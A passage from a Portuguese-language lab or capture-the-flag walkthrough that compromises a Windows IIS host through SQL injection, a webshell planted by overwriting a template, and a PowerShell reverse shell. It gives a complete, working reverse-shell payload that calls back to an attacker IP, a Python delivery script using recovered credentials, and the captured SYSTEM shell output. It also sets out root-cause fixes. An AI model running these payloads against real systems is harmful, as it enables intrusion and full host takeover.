**Objetivo:** usar uma porta de saída permitida e obter sessão interativa.

**O que fazer:**

```bash
ss -ltnp '( sport = :445 )'
nc -lvnp 445
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ss -ltnp` | Lista listeners TCP com processos | Confirmar que 445 local estava livre |
| `'( sport = :445 )'` | Filtra pela porta de origem 445 | Não confundir outros serviços |
| `nc -lvnp 445` | Escuta TCP 445 | Aproveitar o egress permitido |

O payload PowerShell completo executado dentro do script Python foi:

```powershell
$client=New-Object System.Net.Sockets.TCPClient('192.168.45.240',445);$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){$data=(New-Object System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1|Out-String);$sendback2=$sendback+'PS '+(pwd).Path+'> ';$sendbyte=([Text.Encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

O wrapper completo que codificou, autenticou e entregou esse payload foi:

```bash
python3 - <<'PY'
import base64,requests
from bs4 import BeautifulSoup
ps="$client=New-Object System.Net.Sockets.TCPClient('192.168.45.240',445);$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){$data=(New-Object System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1|Out-String);$sendback2=$sendback+'PS '+(pwd).Path+'> ';$sendbyte=([Text.Encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
cmd='powershell.exe -NoProfile -NonInteractive -EncodedCommand '+base64.b64encode(ps.encode('utf-16le')).decode()
U='http://192.168.178.63:450/'
s=requests.Session(); x=BeautifulSoup(s.get(U,timeout=10).text,'html.parser');d={i['name']:i.get('value','') for i in x.select('input[type=hidden][name]')};d.update({'ctl00$ContentPlaceHolder1$UsernameTextBox':'butch','ctl00$ContentPlaceHolder1$PasswordTextBox':'awesomedude','ctl00$ContentPlaceHolder1$LoginButton':'Enter'});s.post(U,data=d,timeout=15)
try: s.get(U+'repo.aspx',params={'cmd':cmd},timeout=8); print('processo terminou')
except requests.ReadTimeout: print('processo ativo; verificar listener 445')
PY
```

| Parâmetro/elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `base64.b64encode` | Codifica bytes em Base64 | Gerar argumento aceito por `-EncodedCommand` |
| `.encode('utf-16le')` | Converte texto para UTF-16LE | Formato esperado pelo Windows PowerShell |
| `-NonInteractive` | Desativa prompts interativos locais | Evitar bloqueios no processo web |
| `-EncodedCommand` | Decodifica e executa Base64 | Evitar conflitos de aspas entre HTTP, C# e `cmd.exe` |
| `params={'cmd':cmd}` | Entrega a linha pelo parâmetro vulnerável do template | Fazer o IIS iniciar PowerShell |
| `timeout=8` | Interrompe apenas a espera do cliente HTTP | O processo remoto continua mantendo a shell |
| `except requests.ReadTimeout` | Trata a requisição longa como estado esperado | Não confundir shell ativa com falha |

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `TCPClient(...,445)` | Conecta ao listener do atacante | Criar canal reverso pela porta permitida |
| `GetStream()` | Obtém o fluxo da conexão | Ler comandos e devolver saídas |
| `0..65535` | Cria buffer de até 65.536 bytes | Receber comandos interativos |
| `|%{0}` | Pipe para alias de `ForEach-Object`, preenchendo zeros | Inicializar o array de bytes |
| `while` | Mantém o canal enquanto houver dados | Sessão persistente |
| `iex` | Alias de `Invoke-Expression` | Executar comandos recebidos |
| `2>&1` | Junta stderr em stdout | Retornar também mensagens de erro |
| `| Out-String` | Converte objetos PowerShell em texto | Enviar resultado pelo socket |
| `+` | Concatena strings | Acrescentar prompt e caminho atual |
| `Write`/`Flush` | Envia bytes imediatamente | Resposta interativa |

**Saída obtida:**

```text
connect to [192.168.45.240] from (UNKNOWN) [192.168.178.63] 49736
whoami
nt authority\system
PS C:\windows\system32\inetsrv> hostname
butch
PS C:\windows\system32\inetsrv> pwd
Path
----
C:\windows\system32\inetsrv
```

**O que observar:** a conexão veio do alvo correto e `whoami` confirmou SYSTEM dentro da shell reversa, não apenas na resposta HTTP.

**Por quê / decisão:** objetivo de acesso privilegiado alcançado; coletar as provas sem privesc adicional.

### 8.3 Descobrir e ler as flags

**Objetivo:** localizar os nomes antes de ler, preservando a origem concreta de cada caminho.

**O que fazer:**

```powershell
Get-ChildItem C:\Users -Force
Get-ChildItem C:\Users -Filter proof.txt -Recurse -Force -ErrorAction SilentlyContinue | Select-Object -ExpandProperty FullName
Get-ChildItem C:\Users -Filter local.txt -Recurse -Force -ErrorAction SilentlyContinue | Select-Object -ExpandProperty FullName
Get-ChildItem C:\Users\Administrator\Desktop -Force
Get-Content C:\Users\Administrator\Desktop\proof.txt
Get-ChildItem C:\Users\butch\Desktop -Force
Get-Content C:\Users\butch\Desktop\local.txt
```

| Parâmetro/elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `Get-ChildItem` | Lista arquivos/diretórios | Descobrir usuários e provas |
| `-Filter` | Filtra pelo nome | Buscar somente a flag desejada |
| `-Recurse` | Percorre subdiretórios | Encontrar desktops sem adivinhar o caminho final |
| `-Force` | Inclui itens ocultos | Não perder provas ocultas |
| `-ErrorAction SilentlyContinue` | Suprime erros de acesso | Manter a busca legível |
| `|` | Envia objetos ao próximo cmdlet | Passar resultados ao `Select-Object` |
| `-ExpandProperty FullName` | Imprime o caminho completo | Produzir origem inequívoca |
| `Get-Content` | Lê conteúdo textual | Coletar a prova somente após descobri-la |

**Saída obtida:**

```text
C:\Users\Administrator\Desktop\proof.txt
C:\Users\butch\Desktop\local.txt

Directory: C:\Users\Administrator\Desktop
-a---- 7/14/2026 1:42 PM 34 proof.txt
47e65807d2ffaecc8a40dfcfb0095228

Directory: C:\Users\butch\Desktop
-a---- 7/14/2026 1:42 PM 34 local.txt
412ddf15b89b750dd8852133209fed73
```

**O que observar:** ambas as provas foram acessíveis diretamente porque o processo IIS já executava como SYSTEM.

**Por quê / decisão:** a cadeia estava concluída; não houve etapa separada de escalada de privilégios.

## Limpeza e restauração

**Objetivo:** encerrar a shell, restaurar exatamente os 1.014 bytes publicados em `/dev/site.master.txt` sob o nome `site.master` e confirmar que o parâmetro `cmd` deixou de executar.

Primeiro, `exit` foi enviado à reverse shell. Em seguida foi executado:

> ⚠️ A restauração também sobrescreve um arquivo crítico, mas usa o conteúdo original obtido da própria instância.

```bash
python3 - <<'PY'
import requests
from bs4 import BeautifulSoup
U='http://192.168.178.63:450/'
original=requests.get(U+'dev/site.master.txt',timeout=10).content
print('template original:',len(original),'bytes')
s=requests.Session(); soup=BeautifulSoup(s.get(U,timeout=10).text,'html.parser')
data={x['name']:x.get('value','') for x in soup.select('input[type=hidden][name]')}
data.update({'ctl00$ContentPlaceHolder1$UsernameTextBox':'butch','ctl00$ContentPlaceHolder1$PasswordTextBox':'awesomedude','ctl00$ContentPlaceHolder1$LoginButton':'Enter'})
r=s.post(U,data=data,timeout=15)
soup=BeautifulSoup(r.text,'html.parser'); up={x['name']:x.get('value','') for x in soup.select('input[type=hidden][name]')}; up['ctl00$ContentPlaceHolder1$UploadButton']='Upload'
r=s.post(U+'repo.aspx',data=up,files={'ctl00$ContentPlaceHolder1$File1':('site.master',original,'application/octet-stream')},timeout=20)
print('restauração:',r.status_code,'File uploaded successfully!' in r.text)
r=s.get(U+'repo.aspx',params={'cmd':'whoami'},timeout=20)
text=BeautifulSoup(r.text,'html.parser').get_text(' ',strip=True)
print('webshell removido:', 'nt authority\\system' not in text.lower(), 'status:',r.status_code)
print(text[:250])
PY
ss -ltnp '( sport = :445 or sport = :4444 )'
```

| Parâmetro/elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `.content` | Obtém os bytes da resposta | Preservar o template original sem transformação textual |
| `len(original)` | Conta bytes recebidos | Comparar com os 1.014 bytes do índice `/dev` |
| `files={...original...}` | Envia os bytes com nome `site.master` | Restaurar o template no mesmo destino |
| `'nt authority\\system' not in text.lower()` | Testa ausência da assinatura do webshell | Confirmar remoção do código malicioso |
| `or` no filtro de `ss` | Aceita porta 445 ou 4444 | Confirmar que ambos os listeners locais fecharam |

**Saída obtida:**

```text
template original: 1014 bytes
restauração: 200 True
webshell removido: True status: 200
Butch Welcome to Butch Repository Welcome to Butch's Ultimate File Repository! Drop your files here for safekeeping...
State Recv-Q Send-Q Local Address:Port Peer Address:PortProcess
```

> (saída truncada — a real é maior; os três pontos depois de `safekeeping` fazem parte do texto literal da aplicação.)

**O que observar:** não havia linhas de listener após o cabeçalho do `ss`, a aplicação continuava funcional e `cmd=whoami` não retornava mais SYSTEM.

**Por quê / decisão:** remover o mecanismo persistente criado durante o laboratório e deixar o serviço operacional.

## Troubleshooting real

| Falha observada | Hipótese | Teste e resultado | Correção aplicada |
|---|---|---|---|
| Bypass `' OR 1=1--` não autenticou | A aplicação pode comparar hash fora da consulta ou exigir outra sintaxe | Resposta permaneceu `Invalid username or passkey` | Usar stacked query e canal temporal |
| `CONVERT` não revelou valores | O caminho era blind ou a linha não era avaliada | Não surgiu erro contendo `DB_NAME()` | Migrar para `WAITFOR DELAY` |
| sqlmap gerou 313 respostas 500 | Exceções vazavam conexões do pool | POST retornou `Timeout expired... connection from the pool` | Encerrar sqlmap e usar poucos payloads sem erro |
| Feroxbuster amplo só encontrou páginas conhecidas inicialmente | Wordlist de arquivos não priorizou diretórios como `/dev` | O scan foi interrompido por objetividade | Referência pública apontou `/dev`; o índice foi validado via curl |
| Reverse shell TCP 4444 não conectou | Filtragem de egress | `Test-NetConnection ... -Port 4444` retornou `False` | Mudar listener e payload para TCP 445 |
| Trigger HTTP na 445 ficou aberto | O processo PowerShell estava mantendo a requisição | Netcat recebeu conexão do alvo | Comportamento esperado; operar pela shell |

## Causa-raiz e correções

| Vulnerabilidade | Causa-raiz | Impacto verificado | Correção recomendada |
|---|---|---|---|
| SQLi no usuário | Concatenação direta da entrada numa consulta MSSQL | Consultas stacked, enumeração blind e alteração potencial de dados | Consultas parametrizadas, conta SQL com mínimo privilégio e erros genéricos |
| Stack trace exposto | Tratamento de exceção inseguro | Revelou `System.Data.SqlClient` e detalhes internos | `customErrors`/tratamento central e logging somente no servidor |
| Credencial exposta | A senha apareceu numa referência pública desta máquina; o método original de obtenção não foi repetido nesta sessão | Login administrativo validado no alvo | Rotacionar senha, usar hash adaptativo com salt (`Argon2id`, `bcrypt` ou `PBKDF2`) e MFA |
| Directory listing em `/dev` | Artefatos de desenvolvimento publicados | Exposição do template e nomes internos | Remover `/dev`, desabilitar browsing e separar artefatos do web root |
| Upload com nome controlado | Arquivos foram gravados na raiz com nome original | Sobrescrita de `site.master` | Armazenar fora do web root, renomear no servidor, allowlist e negar overwrite |
| C# inline em template substituível | ASP.NET compilou arquivo controlado pelo atacante | RCE como SYSTEM | Deploy imutável, ACL de escrita restrita e pré-compilação |
| IIS como SYSTEM | Identidade do application pool excessivamente privilegiada | Comprometimento direto de todo o host | Conta de serviço dedicada e de baixo privilégio |
| Egress TCP 445 permitido | Filtragem de saída incompleta | Reverse shell SYSTEM | Allowlist estrita de destinos/portas e monitoramento de conexões anômalas |

## Cadeia de exploração

```text
192.168.178.63:450
  -> login ASP.NET vulnerável a SQLi stacked/time-based
  -> DB_NAME() = butch
  -> users(username,password_hash)
  -> butch / awesomedude validado
  -> upload autenticado grava no web root
  -> /dev/site.master.txt revela estrutura do master page
  -> site.master malicioso sobrescreve template
  -> ?cmd=whoami retorna nt authority\system
  -> TCP 4444 bloqueado
  -> TCP 445 permitido
  -> PowerShell reverse shell SYSTEM
  -> local.txt e proof.txt
```

## Glossário

| Termo | Explicação |
|---|---|
| ASP.NET | Framework web da Microsoft usado pelo alvo |
| ASPX | Extensão de página executável ASP.NET |
| Web Forms | Modelo ASP.NET baseado em páginas, controles e estado |
| `VIEWSTATE` | Campo que serializa estado de controles entre requisições |
| `EVENTVALIDATION` | Campo que valida eventos aceitos pelo Web Forms |
| SQLi | Injeção de SQL por entrada concatenada numa consulta |
| Blind SQLi | Injeção sem retorno direto dos dados; usa diferenças booleanas ou temporais |
| MSSQL | Microsoft SQL Server |
| SQL | Linguagem usada para consultar e modificar bancos relacionais |
| DBMS | Sistema gerenciador de banco de dados |
| UNION | Operador SQL que combina linhas de consultas compatíveis |
| EUSTQ | Sigla do sqlmap para técnicas error, UNION, stacked, time e inline query |
| Stacked query | Nova instrução SQL anexada após ponto e vírgula |
| `WAITFOR DELAY` | Comando MSSQL que introduz espera controlada |
| WAF | Firewall de aplicação web; o alerta do sqlmap foi heurístico, não comprovação |
| Pool de conexões | Conjunto reutilizável de conexões com o banco |
| IIS | Servidor web Microsoft Internet Information Services |
| HTTP/HTTPS | Protocolo web e sua variante protegida por TLS |
| HTTPAPI | Componente HTTP do Windows identificado na porta WinRM |
| HTML/XHTML | Linguagens de marcação usadas pelas páginas retornadas |
| GET/POST | Métodos HTTP usados para leitura e envio de dados |
| URL | Endereço de um recurso web |
| DNS | Serviço que converte nomes em endereços |
| ICMP | Protocolo usado, entre outras funções, por descoberta tipo ping |
| TLS/SSL | Protocolos criptográficos testados ao verificar HTTPS |
| FTP | Protocolo de transferência exposto na TCP 21 |
| SMTP/ESMTP | Protocolo de e-mail e sua versão estendida na TCP 25 |
| Master page | Template ASP.NET compartilhado por páginas filhas |
| Code-behind | Código C# associado à apresentação ASP.NET |
| Multipart | Formato HTTP usado para envio de arquivos |
| MIME | Rótulo que descreve o tipo do conteúdo enviado por HTTP |
| RCE | Execução remota de código |
| Webshell | Código acessível via web que executa comandos |
| Reverse shell | Shell em que o alvo inicia a conexão ao atacante |
| Egress | Tráfego que sai do alvo |
| TCP | Protocolo orientado a conexão usado no listener |
| VPN | Rede privada usada para alcançar o laboratório |
| SYN | Flag TCP usada pelo scan `-sS` para sondar portas |
| ACL | Lista de controle de acesso de arquivos, processos ou rede |
| IPS | Sistema de prevenção de intrusão |
| MFA | Autenticação com mais de um fator |
| PBKDF2 | Função adaptativa de derivação de senha recomendada como alternativa segura |
| DTD | Declaração de tipo do documento XHTML original |
| W3C | Organização que publica padrões web citados pelo template |
| ASCII | Codificação de caracteres usada no fluxo da reverse shell |
| SIGTERM | Sinal de término enviado ao processo sqlmap local |
| Netcat | Utilitário simples para conexões e listeners TCP |
| PowerShell | Shell e linguagem de automação do Windows |
| Base64 | Codificação textual usada com `-EncodedCommand` |
| UTF-16LE | Codificação exigida pelo PowerShell para `-EncodedCommand` |
| XML | Linguagem de marcação usada em uma das saídas persistidas pelo Nmap |
| SYSTEM | Identidade local mais privilegiada do Windows |
| WinRM | Serviço de administração remota do Windows, normalmente na 5985 |
| SMB | Protocolo de compartilhamento Windows na TCP 445 |
| NSE | Nmap Scripting Engine |
| stdout | Fluxo de saída normal de um processo |
| stderr | Fluxo de mensagens de erro de um processo |
| callback | Conexão iniciada pelo alvo de volta ao atacante |
| listener | Processo local aguardando uma conexão |

## Checklist final

- Confirmar rota e IP de callback antes de gerar payload.
- Fazer scan completo; serviços web podem estar em portas não padrão.
- Comparar resposta controle com caracteres delimitadores antes de automatizar.
- Em ASP.NET Web Forms, renovar e reenviar campos ocultos.
- Usar controle verdadeiro e falso em SQLi temporal.
- Evitar automação agressiva quando exceções esgotam o pool.
- Validar no alvo toda informação obtida em walkthrough externo.
- Descobrir caminhos com listagem ou busca antes de lê-los.
- Tratar qualquer upload no web root como possibilidade de overwrite.
- Preservar a estrutura obrigatória do template antes de sobrescrevê-lo.
- Confirmar RCE com saída real antes de tentar shell.
- Testar filtragem de egress quando o listener não recebe conexão.
- Confirmar identidade, hostname e diretório dentro da sessão recebida.
- Listar a pasta da flag antes de usar `Get-Content`.
- Registrar falhas e correções; não reescrever a exploração como caminho perfeito.

## Auditoria do documento

| Bloco | Item | Status | Ação tomada |
|---|---|---|---|
| A | A1 Frontmatter | ✅ | Campos obrigatórios incluídos |
| A | A2 Índice | ✅ | Links para todas as fases principais |
| A | A3 Pré-requisitos | ✅ | Tabela antes da Fase 1 |
| A | A4 Como pensar | ✅ | Diagrama antes dos comandos |
| A | A5 Glossário | ✅ | Termos técnicos do corpo incluídos |
| A | A6 Checklist | ✅ | Checklist operacional ao final |
| A | A7 Causa-raiz | ✅ | Vulnerabilidade, causa e correção mapeadas |
| B | B1 Decisões sem suporte | ✅ | Hipótese, teste, saída e decisão preservados |
| B | B2 Variáveis de shell | ✅ | IPs reais nos comandos; variáveis internas só nos scripts completos |
| B | B3 Truncamento | ✅ | Cada redução de saída tem aviso explícito |
| B | B4 Tabelas de parâmetros | ✅ | Comandos novos possuem tabela/explicação próxima |
| B | B5 Caminhos sem descoberta | ✅ | Diretórios listados antes das leituras |
| B | B6 Scripts externos | ✅ | Payloads e scripts necessários estão completos |
| B | B7 Destrutivos sem aviso | ✅ | Overwrite do template tem aviso inline |
| B | B8 Fontes sem URL | ✅ | Referências externas têm URLs completas |
| B | B9 Operadores | ✅ | Pipes, redirecionamentos e elementos compostos explicados |
| C | C1/C2 Glossário | ✅ | Acrônimos e termos relevantes mapeados |
| D | D1 Linearidade | ✅ | Resultados aparecem antes das decisões dependentes |
| D | D2 Flags | ✅ | `Get-ChildItem` precede `Get-Content` |
| E | E1 Objetivo das ferramentas | ✅ | Ferramentas introduzidas com finalidade explícita |
